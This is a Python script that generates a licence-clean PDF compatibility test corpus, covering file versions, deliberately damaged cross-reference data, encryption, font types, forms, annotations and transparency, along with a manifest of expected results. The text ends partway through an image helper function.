#!/usr/bin/env python3
# Copyright (c) 2026 Casual Office
# SPDX-License-Identifier: Apache-2.0
"""
Compatibility corpus generator (deterministic, licence-clean).

Every file is GENERATED here from scratch — raw object writers + pikepdf (MPL,
harness-only, never shipped) + PyMuPDF (harness-only) + pyHanko (MIT,
harness-only) — using only OFL fonts already vendored in this repo
(packages/pdf-sdk/src/fonts, tools/render-parity/fixtures/*-test.ttf). Nothing
third-party is redistributed, so the corpus has no licence questions; it is
regenerated at test time (not committed).

    python3 tools/render-parity/compat/make-corpus.py <outDir>

Writes <outDir>/*.pdf + <outDir>/manifest.json — one entry per file:
  { file, group, feature, pages, text, password, encrypted, signed, expect }
where `expect` is 'open' | 'password' | 'degrade' (XFA-only: opens, shows the
fallback page) and `text` is a snippet that must be extractable (or null).
"""
import io
import json
import os
import struct
import sys
import zlib

import fitz  # PyMuPDF
import pikepdf
from pikepdf import Array, Dictionary, Name, String
from PIL import Image, ImageCms, ImageDraw

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, '..', '..', '..'))
FONTS = os.path.join(ROOT, 'packages', 'pdf-sdk', 'src', 'fonts')
FIXTURES = os.path.join(HERE, '..', 'fixtures')

OUT = sys.argv[1] if len(sys.argv) > 1 else os.path.join(HERE, 'corpus')
os.makedirs(OUT, exist_ok=True)
MANIFEST = []


def entry(file, group, feature, pages=1, text='Compat', password=None, encrypted=False, signed=False, expect='open', **extra):
    e = dict(file=file, group=group, feature=feature, pages=pages, text=text, password=password,
             encrypted=encrypted, signed=signed, expect=expect)
    e.update(extra)
    MANIFEST.append(e)


# ── helpers ─────────────────────────────────────────────────────────────────

def helv(pdf):
    return pdf.make_indirect(Dictionary(Type=Name.Font, Subtype=Name.Type1, BaseFont=Name.Helvetica,
                                        Encoding=Name.WinAnsiEncoding))


def text_ops(s, x=72, y=700, size=24, font='/F1'):
    return f'BT {font} {size} Tf {x} {y} Td ({s}) Tj ET\n'.encode('latin-1')


def add_page(pdf, content, resources=None, mediabox=(0, 0, 612, 792), **extra):
    res = Dictionary(resources or {})
    page = Dictionary(Type=Name.Page, MediaBox=Array(list(mediabox)), Resources=res,
                      Contents=pdf.make_stream(content))
    for k, v in extra.items():
        page[Name('/' + k)] = v
    pdf.pages.append(pikepdf.Page(page))
    return pdf.pages[-1]


def simple_doc(label, pages=1, version=None):
    pdf = pikepdf.new()
    f = helv(pdf)
    for i in range(pages):
        add_page(pdf, text_ops(f'Compat {label} page {i + 1}') + text_ops('The quick brown fox jumps over the lazy dog.', y=660, size=12),
                 {'/Font': Dictionary(F1=f)})
    return pdf


def save(pdf, name, **kw):
    pdf.save(os.path.join(OUT, name), deterministic_id='encryption' not in kw, **kw)


def raw_pdf(objs, version='1.3', root=1, info=None, corrupt_offsets=0, omit_xref=False):
    """Write a classic-xref PDF from {num: bytes-body}. Returns bytes."""
    out = io.BytesIO()
    out.write(f'%PDF-{version}\n%\xe2\xe3\xcf\xd3\n'.encode('latin-1'))
    offs = {}
    for n in sorted(objs):
        offs[n] = out.tell()
        out.write(f'{n} 0 obj\n'.encode() + objs[n] + b'\nendobj\n')
    xref = out.tell()
    size = max(objs) + 1
    if not omit_xref:
        out.write(f'xref\n0 {size}\n0000000000 65535 f \n'.encode())
        for n in range(1, size):
            o = offs.get(n)
            out.write((f'{(o + corrupt_offsets) if o is not None else 0:010d} 00000 n \n' if o is not None else '0000000000 65535 f \n').encode())
    tr = f'trailer\n<< /Size {size} /Root {root} 0 R' + (f' /Info {info} 0 R' if info else '') + ' >>\n'
    out.write(tr.encode())
    out.write(f'startxref\n{xref + (7 if omit_xref else 0)}\n%%EOF\n'.encode())
    return out.getvalue(), offs, xref


def stream(body, extra=''):
    if isinstance(body, str):
        body = body.encode('latin-1')
    return f'<< /Length {len(body)} {extra}>>\nstream\n'.encode() + body + b'\nendstream'


def basic_objs(label):
    content = text_ops(f'Compat {label}') + text_ops('The quick brown fox jumps over the lazy dog.', y=660, size=12)
    return {
        1: b'<< /Type /Catalog /Pages 2 0 R >>',
        2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
        3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>',
        4: stream(content),
        5: b'<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>',
        6: b'<< /Producer (casual-pdf compat corpus) /Title (Compat) >>',
    }


def write(name, data):
    with open(os.path.join(OUT, name), 'wb') as f:
        f.write(data)


def subset_font(path, text, flavor_cff=False):
    from fontTools import subset
    from fontTools.ttLib import TTFont
    font = TTFont(path)
    opts = subset.Options()
    opts.notdef_outline = True
    opts.name_IDs = ['*']
    opts.layout_features = []
    opts.drop_tables += ['GSUB', 'GPOS', 'GDEF', 'STAT', 'avar', 'fvar', 'gvar', 'HVAR', 'MVAR', 'cvar']
    sub = subset.Subsetter(opts)
    sub.populate(text=text)
    sub.subset(font)
    buf = io.BytesIO()
    font.save(buf)
    return buf.getvalue(), font


# ── 1. versions / file structure ────────────────────────────────────────────

data, _, _ = raw_pdf(basic_objs('v1.3 classic xref'), version='1.3', info=6)
write('v13-classic.pdf', data)
entry('v13-classic.pdf', 'structure', 'PDF 1.3, classic xref table')

for v in ['1.4', '1.6', '1.7']:
    pdf = simple_doc(f'v{v}')
    save(pdf, f'v{v.replace(".", "")}.pdf', force_version=v, object_stream_mode=pikepdf.ObjectStreamMode.disable)
    entry(f'v{v.replace(".", "")}.pdf', 'structure', f'PDF {v}')

pdf = simple_doc('v2.0', pages=2)
save(pdf, 'v20.pdf', force_version='2.0')
entry('v20.pdf', 'structure', 'PDF 2.0 header', pages=2)

pdf = simple_doc('object streams', pages=3)
save(pdf, 'objstm-xrefstream.pdf', object_stream_mode=pikepdf.ObjectStreamMode.generate, force_version='1.5')
entry('objstm-xrefstream.pdf', 'structure', 'object streams + xref stream (1.5)', pages=3)

pdf = simple_doc('linearized', pages=4)
save(pdf, 'linearized.pdf', linearize=True)
entry('linearized.pdf', 'structure', 'linearized (fast web view)', pages=4)

# Incremental update: base + an appended revision that adds a 2nd content stream
# and rewrites the Info dict.
base, offs, xref0 = raw_pdf(basic_objs('incremental base'), version='1.4', info=6)
inc = io.BytesIO()
inc.write(base)
add = {
    3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> /Contents [4 0 R 7 0 R] >>',
    6: b'<< /Producer (casual-pdf compat corpus, rev 2) /Title (Compat incremental) >>',
    7: stream(text_ops('Compat revision two', y=600)),
}
noffs = {}
for n in sorted(add):
    noffs[n] = inc.tell()
    inc.write(f'{n} 0 obj\n'.encode() + add[n] + b'\nendobj\n')
x2 = inc.tell()
inc.write(b'xref\n3 1\n' + f'{noffs[3]:010d} 00000 n \n'.encode() + b'6 2\n' + f'{noffs[6]:010d} 00000 n \n{noffs[7]:010d} 00000 n \n'.encode())
inc.write(f'trailer\n<< /Size 8 /Root 1 0 R /Info 6 0 R /Prev {xref0} >>\nstartxref\n{x2}\n%%EOF\n'.encode())
write('incremental.pdf', inc.getvalue())
entry('incremental.pdf', 'structure', 'incremental update (2 revisions)', text='revision two')

pdf = simple_doc('many pages', pages=1)
for i in range(199):
    pdf.pages.append(pdf.pages[0])
save(pdf, 'many-pages-200.pdf', object_stream_mode=pikepdf.ObjectStreamMode.generate)
entry('many-pages-200.pdf', 'structure', '200 pages (shared content)', pages=200)

# Deep page tree with inherited Resources / MediaBox / Rotate.
objs = {
    1: b'<< /Type /Catalog /Pages 2 0 R >>',
    2: b'<< /Type /Pages /Kids [3 0 R] /Count 2 /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> >>',
    3: b'<< /Type /Pages /Parent 2 0 R /Kids [7 0 R 8 0 R] /Count 2 /Rotate 90 >>',
    4: stream(text_ops('Compat inherited attributes')),
    5: b'<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>',
    7: b'<< /Type /Page /Parent 3 0 R /Contents 4 0 R >>',
    8: b'<< /Type /Page /Parent 3 0 R /Contents 4 0 R /Rotate 0 >>',
}
write('page-tree-inherited.pdf', raw_pdf(objs, version='1.4')[0])
entry('page-tree-inherited.pdf', 'structure', 'nested page tree, inherited Resources/MediaBox/Rotate', pages=2)

# ── 2. damaged files (need repair) ──────────────────────────────────────────

write('broken-xref-offsets.pdf', raw_pdf(basic_objs('broken xref'), version='1.4', corrupt_offsets=37)[0])
entry('broken-xref-offsets.pdf', 'damaged', 'xref offsets all wrong (repair by scan)')

write('broken-no-xref.pdf', raw_pdf(basic_objs('no xref'), version='1.4', omit_xref=True)[0])
entry('broken-no-xref.pdf', 'damaged', 'xref table missing, startxref dangling')

objs = basic_objs('bad length')
objs[4] = objs[4].replace(b'/Length ', b'/Length 9', 1)  # declared length wrong
write('broken-stream-length.pdf', raw_pdf(objs, version='1.4')[0])
entry('broken-stream-length.pdf', 'damaged', 'content stream /Length wrong')

data, _, _ = raw_pdf(basic_objs('truncated tail'), version='1.4')
write('broken-truncated-trailer.pdf', data[: data.rfind(b'trailer')])
entry('broken-truncated-trailer.pdf', 'damaged', 'file truncated before trailer', expect='unreadable')

# ── 3. encryption ───────────────────────────────────────────────────────────

ENC = [
    ('enc-rc4-40.pdf', 'RC4 40-bit (R2)', dict(R=2, metadata=False, aes=False), 'user'),
    ('enc-rc4-128.pdf', 'RC4 128-bit (R3)', dict(R=3, metadata=False, aes=False), 'user'),
    ('enc-aes-128.pdf', 'AES-128 (R4)', dict(R=4, aes=True), 'user'),
    ('enc-aes-256.pdf', 'AES-256 (R6)', dict(R=6, aes=True), 'user'),
    ('enc-owner-only-aes256.pdf', 'owner password only, AES-256 (restrictions)', dict(R=6, aes=True), ''),
    ('enc-owner-only-rc4.pdf', 'owner password only, RC4-128 (restrictions)', dict(R=3, metadata=False, aes=False), ''),
]
for name, feat, kw, user in ENC:
    pdf = simple_doc(feat.split(' (')[0].replace(',', ''), pages=2)
    allow = pikepdf.Permissions(extract=False, modify_other=False) if user == '' else pikepdf.Permissions()
    save(pdf, name, encryption=pikepdf.Encryption(owner='owner', user=user, allow=allow, **kw))
    entry(name, 'encryption', feat, pages=2, password=user or None, encrypted=True,
          expect='password' if user else 'open')

# ── 4. fonts ─────────────────────────────────────────────────────────────────

objs = {
    1: b'<< /Type /Catalog /Pages 2 0 R >>',
    2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R /F2 6 0 R /F3 7 0 R /F4 8 0 R >> >> /Contents 4 0 R >>',
    4: stream(text_ops('Compat Helvetica') + text_ops('Compat Times', y=650, font='/F2') + text_ops('Compat Courier', y=600, font='/F3') + b'BT /F4 24 Tf 72 550 Td (abc) Tj ET'),
    5: b'<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
    6: b'<< /Type /Font /Subtype /Type1 /BaseFont /Times-Roman /Encoding /WinAnsiEncoding >>',
    7: b'<< /Type /Font /Subtype /Type1 /BaseFont /Courier /Encoding /MacRomanEncoding >>',
    8: b'<< /Type /Font /Subtype /Type1 /BaseFont /Symbol >>',
}
write('font-type1-std14.pdf', raw_pdf(objs, version='1.4')[0])
entry('font-type1-std14.pdf', 'fonts', 'Type1 standard-14, NOT embedded (Helvetica/Times/Courier/Symbol)', text='Compat Times')

LATIN = 'Compat TrueTypeembdedCFFhxl0123456789 .abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ'
ttf, ttfont = subset_font(os.path.join(FONTS, 'Arimo.ttf'), LATIN)
cmap = ttfont.getBestCmap()
upm = ttfont['head'].unitsPerEm
widths = ' '.join(str(round(ttfont['hmtx'][cmap[c]][0] * 1000 / upm)) if c in cmap else '0' for c in range(32, 127))


def simple_tt_objs(embed):
    o = {
        1: b'<< /Type /Catalog /Pages 2 0 R >>',
        2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
        3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>',
        4: stream(text_ops('Compat TrueType ' + ('embedded' if embed else 'not embedded'))),
        5: f'<< /Type /Font /Subtype /TrueType /BaseFont /{"ABCDEF+Arimo" if embed else "Arial"} /FirstChar 32 /LastChar 126 /Widths [{widths}] /Encoding /WinAnsiEncoding /FontDescriptor 6 0 R >>'.encode(),
        6: (f'<< /Type /FontDescriptor /FontName /{"ABCDEF+Arimo" if embed else "Arial"} /Flags 32 /FontBBox [-200 -300 1200 1000] /ItalicAngle 0 /Ascent 905 /Descent -212 /CapHeight 716 /StemV 80'
            + (' /FontFile2 7 0 R' if embed else '') + ' >>').encode(),
    }
    if embed:
        z = zlib.compress(ttf)
        o[7] = f'<< /Length {len(z)} /Length1 {len(ttf)} /Filter /FlateDecode >>\nstream\n'.encode() + z + b'\nendstream'
    return o


write('font-truetype-embedded.pdf', raw_pdf(simple_tt_objs(True), version='1.4')[0])
entry('font-truetype-embedded.pdf', 'fonts', 'simple TrueType, embedded subset (FontFile2)', text='Compat TrueType embedded', embeddedFont='Arimo')
write('font-truetype-nonembedded.pdf', raw_pdf(simple_tt_objs(False), version='1.4')[0])
entry('font-truetype-nonembedded.pdf', 'fonts', 'simple TrueType (Arial), NOT embedded', text='Compat TrueType')


def build_cff():
    """A bare CFF (Type1C) font built from Tinos outlines via fontTools."""
    from fontTools.fontBuilder import FontBuilder
    from fontTools.pens.t2CharStringPen import T2CharStringPen
    from fontTools.ttLib import TTFont
    src = TTFont(os.path.join(FONTS, 'Tinos-Regular.ttf'))
    scmap = src.getBestCmap()
    gs = src.getGlyphSet()
    chars = sorted(set(LATIN))
    names = ['.notdef'] + [scmap[ord(c)] for c in chars if ord(c) in scmap]
    names = list(dict.fromkeys(names))
    charstrings, metrics = {}, {}
    for n in names:
        pen = T2CharStringPen(gs[n].width, gs)
        gs[n].draw(pen)
        charstrings[n] = pen.getCharString()
        metrics[n] = (gs[n].width, 0)
    fb = FontBuilder(src['head'].unitsPerEm, isTTF=False)
    fb.setupGlyphOrder(names)
    fb.setupCharacterMap({ord(c): scmap[ord(c)] for c in chars if ord(c) in scmap})
    fb.setupCFF('CompatSerif', {'FullName': 'CompatSerif'}, charstrings, {})
    fb.setupHorizontalMetrics(metrics)
    fb.setupHorizontalHeader(ascent=900, descent=-220)
    fb.setupNameTable({'familyName': 'CompatSerif', 'styleName': 'Regular'})
    fb.setupOS2()
    fb.setupPost()
    buf = io.BytesIO()
    fb.save(buf)
    otf = buf.getvalue()
    from fontTools.ttLib import TTFont as T
    f = T(io.BytesIO(otf))
    cffbuf = io.BytesIO()
    f['CFF '].cff.compile(cffbuf, f)
    gw = {n: round(gs[n].width * 1000 / src['head'].unitsPerEm) for n in names}
    return cffbuf.getvalue(), otf, scmap, gw


cff, otf, scmap, gw = build_cff()
cw = ' '.join(str(gw.get(scmap.get(c), 0)) for c in range(32, 127))
cff_objs = {
    1: b'<< /Type /Catalog /Pages 2 0 R >>',
    2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R /F2 8 0 R >> >> /Contents 4 0 R >>',
    4: stream(text_ops('Compat CFF Type1C') + text_ops('Compat CFF OpenType', y=650, font='/F2')),
    5: f'<< /Type /Font /Subtype /Type1 /BaseFont /ABCDEF+CompatSerif /FirstChar 32 /LastChar 126 /Widths [{cw}] /Encoding /WinAnsiEncoding /FontDescriptor 6 0 R >>'.encode(),
    6: b'<< /Type /FontDescriptor /FontName /ABCDEF+CompatSerif /Flags 34 /FontBBox [-200 -300 1200 1000] /ItalicAngle 0 /Ascent 900 /Descent -220 /CapHeight 660 /StemV 80 /FontFile3 7 0 R >>',
    7: stream(cff, '/Subtype /Type1C '),
    8: f'<< /Type /Font /Subtype /Type1 /BaseFont /BCDEFG+CompatSerif /FirstChar 32 /LastChar 126 /Widths [{cw}] /Encoding /WinAnsiEncoding /FontDescriptor 9 0 R >>'.encode(),
    9: b'<< /Type /FontDescriptor /FontName /BCDEFG+CompatSerif /Flags 34 /FontBBox [-200 -300 1200 1000] /ItalicAngle 0 /Ascent 900 /Descent -220 /CapHeight 660 /StemV 80 /FontFile3 10 0 R >>',
    10: stream(otf, '/Subtype /OpenType '),
}
write('font-cff.pdf', raw_pdf(cff_objs, version='1.6')[0])
entry('font-cff.pdf', 'fonts', 'CFF: FontFile3/Type1C + FontFile3/OpenType', text='Compat CFF Type1C', embeddedFont='CompatSerif')

# Type3: glyphs are drawn boxes; ToUnicode maps them to letters.
t3 = {
    1: b'<< /Type /Catalog /Pages 2 0 R >>',
    2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R /T3 6 0 R >> >> /Contents 4 0 R >>',
    4: stream(text_ops('Compat Type3') + b'BT /T3 40 Tf 72 600 Td (ABAB) Tj ET'),
    5: b'<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
    6: b'<< /Type /Font /Subtype /Type3 /FontBBox [0 0 750 750] /FontMatrix [0.001 0 0 0.001 0 0] /CharProcs 7 0 R /Encoding << /Type /Encoding /Differences [65 /square /triangle] >> /FirstChar 65 /LastChar 66 /Widths [1000 1000] /Resources << >> /ToUnicode 10 0 R >>',
    7: b'<< /square 8 0 R /triangle 9 0 R >>',
    8: stream('1000 0 0 0 750 750 d1 0 0 750 750 re f'),
    9: stream('1000 0 0 0 750 750 d1 0 0 m 375 750 l 750 0 l f'),
    10: stream('/CIDInit /ProcSet findresource begin 12 dict begin begincmap /CMapName /T3 def 1 begincodespacerange <00> <FF> endcodespacerange 2 beginbfchar <41> <0058> <42> <0059> endbfchar endcmap CMapName currentdict /CMap defineresource pop end end'),
}
write('font-type3.pdf', raw_pdf(t3, version='1.4')[0])
entry('font-type3.pdf', 'fonts', 'Type3 font (procedural glyphs) + ToUnicode', text='XYXY')

# CID (Type0) CJK, horizontal (Identity-H) and vertical (Identity-V).
from fontTools.ttLib import TTFont  # noqa: E402
cjk_path = os.path.join(FIXTURES, 'noto-cjk-test.ttf')
cjk = TTFont(cjk_path)
cjk_cmap = cjk.getBestCmap()
order = cjk.getGlyphOrder()
CJK_TEXT = '日本語テスト'
gids = [order.index(cjk_cmap[ord(c)]) for c in CJK_TEXT]
cjk_bytes = open(cjk_path, 'rb').read()
hexs = ''.join(f'{g:04X}' for g in gids)
bf = ' '.join(f'<{g:04X}> <{ord(c):04X}>' for g, c in zip(gids, CJK_TEXT))
tounicode = f'/CIDInit /ProcSet findresource begin 12 dict begin begincmap /CIDSystemInfo << /Registry (Adobe) /Ordering (UCS) /Supplement 0 >> def /CMapName /Adobe-Identity-UCS def /CMapType 2 def 1 begincodespacerange <0000> <FFFF> endcodespacerange {len(gids)} beginbfchar {bf} endbfchar endcmap CMapName currentdict /CMap defineresource pop end end'
for vertical in (False, True):
    enc = 'Identity-V' if vertical else 'Identity-H'
    pos = '300 720 Td' if vertical else '72 600 Td'
    z = zlib.compress(cjk_bytes)
    co = {
        1: b'<< /Type /Catalog /Pages 2 0 R >>',
        2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
        3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R /C1 6 0 R >> >> /Contents 4 0 R >>',
        4: stream(text_ops('Compat CID ' + ('vertical' if vertical else 'horizontal'), y=750, size=14) + f'BT /C1 36 Tf {pos} <{hexs}> Tj ET'.encode()),
        5: b'<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
        6: f'<< /Type /Font /Subtype /Type0 /BaseFont /NotoSansCJKTest /Encoding /{enc} /DescendantFonts [7 0 R] /ToUnicode 10 0 R >>'.encode(),
        7: b'<< /Type /Font /Subtype /CIDFontType2 /BaseFont /NotoSansCJKTest /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /FontDescriptor 8 0 R /DW 1000 /CIDToGIDMap /Identity' + (b' /DW2 [880 -1000]' if vertical else b'') + b' >>',
        8: b'<< /Type /FontDescriptor /FontName /NotoSansCJKTest /Flags 4 /FontBBox [-1000 -300 2000 1000] /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 700 /StemV 80 /FontFile2 9 0 R >>',
        9: f'<< /Length {len(z)} /Length1 {len(cjk_bytes)} /Filter /FlateDecode >>\nstream\n'.encode() + z + b'\nendstream',
        10: stream(tounicode),
    }
    name = f'font-cid-cjk-{"vertical" if vertical else "horizontal"}.pdf'
    write(name, raw_pdf(co, version='1.5')[0])
    entry(name, 'fonts', f'Type0/CIDFontType2 CJK, {enc}', text='日本語', embeddedFont='NotoSansCJKTest')

# ── 5. forms ────────────────────────────────────────────────────────────────

doc = fitz.open()
p = doc.new_page()
p.insert_text((72, 72), 'Compat AcroForm', fontsize=20)
for i, (kind, name, val) in enumerate([
    (fitz.PDF_WIDGET_TYPE_TEXT, 'full_name', 'Ada Lovelace'),
    (fitz.PDF_WIDGET_TYPE_CHECKBOX, 'agree', True),
    (fitz.PDF_WIDGET_TYPE_COMBOBOX, 'country', 'India'),
    (fitz.PDF_WIDGET_TYPE_LISTBOX, 'colour', 'Blue'),
]):
    w = fitz.Widget()
    w.field_type = kind
    w.field_name = name
    w.rect = fitz.Rect(72, 120 + i * 50, 320, 150 + i * 50)
    if kind in (fitz.PDF_WIDGET_TYPE_COMBOBOX, fitz.PDF_WIDGET_TYPE_LISTBOX):
        w.choice_values = ['India', 'Kenya', 'Blue', 'Red']
    w.field_value = val
    p.add_widget(w)
doc.save(os.path.join(OUT, 'form-acroform.pdf'))
entry('form-acroform.pdf', 'forms', 'AcroForm: text, checkbox, combo box, list box', fields=['full_name', 'agree', 'country', 'colour'])

xfa = b'<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template xmlns="http://www.xfa.org/schema/xfa-template/3.3/"><subform name="form1"><field name="name"/></subform></template></xdp:xdp>'
xo = {
    1: b'<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [] /XFA 7 0 R >> /NeedsRendering true >>',
    2: b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    3: b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>',
    4: stream(text_ops('Compat XFA: please wait...', size=16)),
    5: b'<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
    7: stream(xfa),
}
write('form-xfa-only.pdf', raw_pdf(xo, version='1.7')[0])
entry('form-xfa-only.pdf', 'forms', 'XFA-only (dynamic) form — must degrade to the fallback page', expect='degrade', text='Compat XFA')

# ── 6. annotations (every type) ─────────────────────────────────────────────

pdf = simple_doc('annotations raw', pages=1)
pg = pdf.pages[0]
A = []


def annot(sub, rect, **kw):
    d = Dictionary(Type=Name.Annot, Subtype=Name('/' + sub), Rect=Array(rect), Contents=String(f'{sub} annotation'),
                   T=String('Compat Author'), F=4, C=Array([1, 0, 0]))
    for k, v in kw.items():
        d[Name('/' + k)] = v
    ref = pdf.make_indirect(d)
    A.append(ref)
    return ref


def quad(x0, y0, x1, y1):
    return Array([x0, y1, x1, y1, x0, y0, x1, y0])


annot('Text', [20, 700, 40, 720], Name=Name.Comment, Open=False)
annot('Link', [72, 690, 300, 720], Border=Array([0, 0, 0]), A=Dictionary(S=Name.URI, URI=String('https://example.org/')))
annot('FreeText', [320, 690, 560, 720], DA=String('/Helv 12 Tf 0 0 1 rg'))
annot('Line', [72, 600, 300, 640], L=Array([72, 610, 300, 630]), LE=Array([Name.OpenArrow, Name.Circle]))
annot('Square', [320, 600, 400, 650], IC=Array([0, 1, 0]))
annot('Circle', [420, 600, 500, 650])
annot('Polygon', [72, 520, 200, 580], Vertices=Array([72, 520, 136, 580, 200, 520]))
annot('PolyLine', [220, 520, 360, 580], Vertices=Array([220, 520, 290, 580, 360, 520]))
annot('Highlight', [72, 655, 400, 680], QuadPoints=quad(72, 655, 400, 680))
annot('Underline', [72, 655, 400, 680], QuadPoints=quad(72, 655, 400, 680))
annot('Squiggly', [72, 655, 400, 680], QuadPoints=quad(72, 655, 400, 680))
annot('StrikeOut', [72, 655, 400, 680], QuadPoints=quad(72, 655, 400, 680))
annot('Stamp', [380, 520, 560, 580], Name=Name.Approved)
annot('Caret', [400, 640, 420, 655])
annot('Ink', [72, 420, 300, 500], InkList=Array([Array([72, 420, 120, 500, 200, 430, 300, 490])]))
popup_parent = annot('Text', [320, 420, 340, 440])
popup = pdf.make_indirect(Dictionary(Type=Name.Annot, Subtype=Name.Popup, Rect=Array([340, 380, 520, 440]), Parent=popup_parent, Open=False))
popup_parent.Popup = popup
A.append(popup)
emb = pdf.make_stream(b'attached file body', Type=Name.EmbeddedFile)
annot('FileAttachment', [540, 420, 560, 440], FS=Dictionary(Type=Name.Filespec, F=String('note.txt'), UF=String('note.txt'), EF=Dictionary(F=emb)), Name=Name.PushPin)
annot('Sound', [20, 380, 40, 400], Sound=pdf.make_stream(b'\x00' * 64, Type=Name.Sound, R=8000, C=1, B=8, E=Name.Raw))
annot('Movie', [60, 340, 160, 400], Movie=Dictionary(F=String('movie.mpg')))
annot('Screen', [180, 340, 280, 400])
annot('PrinterMark', [300, 340, 340, 380])
annot('TrapNet', [0, 0, 612, 792], LastModified=String('D:20260101000000Z'), Version=Array([]), AnnotStates=Array([]))
annot('Watermark', [360, 340, 560, 400], FixedPrint=Dictionary(Type=Name.FixedPrint))
annot('Redact', [72, 280, 300, 320], OverlayText=String('REDACTED'), QuadPoints=quad(72, 280, 300, 320))
annot('3D', [320, 260, 460, 320])
annot('Projection', [480, 260, 560, 320])
annot('RichMedia', [72, 200, 200, 250])
pg.Annots = pdf.make_indirect(Array(A))
save(pdf, 'annots-all-types-raw.pdf')
entry('annots-all-types-raw.pdf', 'annotations', 'every annotation subtype (28), raw — no appearance streams', annots=len(A))

doc = fitz.open()
p = doc.new_page()
p.insert_text((72, 72), 'Compat annotations with appearance streams', fontsize=14)
p.add_text_annot((72, 100), 'sticky note')
p.add_freetext_annot(fitz.Rect(72, 130, 300, 160), 'free text', fontsize=11)
p.add_line_annot((72, 200), (300, 220))
p.add_rect_annot(fitz.Rect(72, 240, 160, 300))
p.add_circle_annot(fitz.Rect(180, 240, 260, 300))
p.add_polygon_annot([(300, 240), (350, 300), (400, 240)])
p.add_polyline_annot([(420, 240), (470, 300), (520, 240)])
p.add_highlight_annot(fitz.Rect(72, 60, 300, 76))
p.add_underline_annot(fitz.Rect(72, 60, 300, 76))
p.add_squiggly_annot(fitz.Rect(72, 60, 300, 76))
p.add_strikeout_annot(fitz.Rect(72, 60, 300, 76))
p.add_stamp_annot(fitz.Rect(72, 320, 260, 380), stamp=0)
p.add_ink_annot([[(72, 420), (120, 480), (200, 430)]])
p.add_file_annot((300, 420), b'hello', 'a.txt')
p.add_caret_annot((330, 420))
doc.save(os.path.join(OUT, 'annots-with-appearances.pdf'))
entry('annots-with-appearances.pdf', 'annotations', 'common annotation types with /AP (PyMuPDF)', annots=15)

# ── 7. optional content, transparency, colour, images ───────────────────────

pdf = simple_doc('optional content')
ocg1 = pdf.make_indirect(Dictionary(Type=Name.OCG, Name=String('Visible layer')))
ocg2 = pdf.make_indirect(Dictionary(Type=Name.OCG, Name=String('Hidden layer')))
pdf.Root.OCProperties = Dictionary(OCGs=Array([ocg1, ocg2]), D=Dictionary(ON=Array([ocg1]), OFF=Array([ocg2]), Order=Array([ocg1, ocg2])))
pg = pdf.pages[0]
pg.Resources.Properties = Dictionary(oc1=ocg1, oc2=ocg2)
pg.contents_add(pdf.make_stream(b'/OC /oc1 BDC ' + text_ops('Compat layer one', y=600) + b' EMC /OC /oc2 BDC ' + text_ops('Compat layer two hidden', y=560) + b' EMC'))
save(pdf, 'optional-content.pdf')
entry('optional-content.pdf', 'graphics', 'optional content groups (layers), one OFF by default', text='layer one')

pdf = simple_doc('transparency')
pg = pdf.pages[0]
gs_mult = Dictionary(Type=Name.ExtGState, BM=Name.Multiply, ca=0.5, CA=0.5)
gs_screen = Dictionary(Type=Name.ExtGState, BM=Name.Screen)
grp = pdf.make_stream(b'0 0 1 rg 0 0 200 200 re f 1 0 0 rg 100 100 200 200 re f', Type=Name.XObject, Subtype=Name.Form,
                      BBox=Array([0, 0, 300, 300]), Group=Dictionary(S=Name.Transparency, I=True, K=True, CS=Name.DeviceRGB))
smask_form = pdf.make_stream(b'0.5 g 0 0 300 300 re f 1 g 50 50 200 200 re f', Type=Name.XObject, Subtype=Name.Form,
                             BBox=Array([0, 0, 300, 300]), Group=Dictionary(S=Name.Transparency, CS=Name.DeviceGray))
gs_smask = Dictionary(Type=Name.ExtGState, SMask=Dictionary(Type=Name.Mask, S=Name.Luminosity, G=smask_form))
pg.Resources.ExtGState = Dictionary(GM=gs_mult, GS=gs_screen, GK=gs_smask)
pg.Resources.XObject = Dictionary(Grp=grp)
pg.contents_add(pdf.make_stream(b'q /GM gs 1 1 0 rg 72 300 250 250 re f Q q /GS gs 0 1 1 rg 150 350 250 250 re f Q q 1 0 0 1 320 100 cm /GK gs /Grp Do Q'))
save(pdf, 'transparency-blend.pdf')
entry('transparency-blend.pdf', 'graphics', 'transparency group (isolated/knockout), blend modes, luminosity soft mask')

srgb = ImageCms.ImageCmsProfile(ImageCms.createProfile('sRGB')).tobytes()


def rgb_img(w=64, h=64, mode='RGB'):
    im = Image.new('RGB', (w, h))
